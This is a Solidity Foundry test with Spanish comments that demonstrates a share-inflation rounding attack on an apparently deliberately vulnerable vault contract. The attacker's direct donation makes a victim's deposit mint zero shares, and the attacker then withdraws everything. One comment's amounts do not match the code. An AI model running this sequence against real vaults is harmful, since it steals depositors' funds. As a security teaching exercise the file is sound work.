// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Test.sol";
import "../src/VaultFloatingVulnerable.sol";


contract VaultVulnerableReentrancyTest is Test {
    VaultFloatingVulnerable vault;
    address victima = makeAddr("victima");
    address atacante = makeAddr("atacante");

    function test_Atacante_VaciaLaVault_conFloatingPointError() public {
        vault = new VaultFloatingVulnerable();
        vm.deal(victima, 10 ether);
        vm.deal(atacante, 10.5 ether);

        //El atacante deposita 1 ether y recibe 2 shares
        vm.prank(atacante);
        vault.deposit{value: 0.5 ether}();
        assertEq(address(vault).balance,0.5 ether);
        assertEq(vault.shares(atacante),1);

        //El atacante inyecta dinero sin usar deposit

        vm.prank(atacante);
        (bool ok, ) = address(vault).call{value: 10 ether}("");
        require(ok);
        assertEq(address(vault).balance,10.5 ether);

        //Una victima deposita plata y no recibe shares
        vm.prank(victima);
        vault.deposit{value: 10 ether}();
        assertEq(address(vault).balance,20.5 ether);
        assertEq(vault.shares(victima),0);


        //El atacante retira su unica share, la cual absorbio el dinero de la victima
        vm.prank(atacante);
        vault.withdraw(1);
        assertEq(vault.shares(victima),0);
        assertEq(address(vault).balance,0 ether);
        assertEq(address(atacante).balance,20.5 ether);



    }
}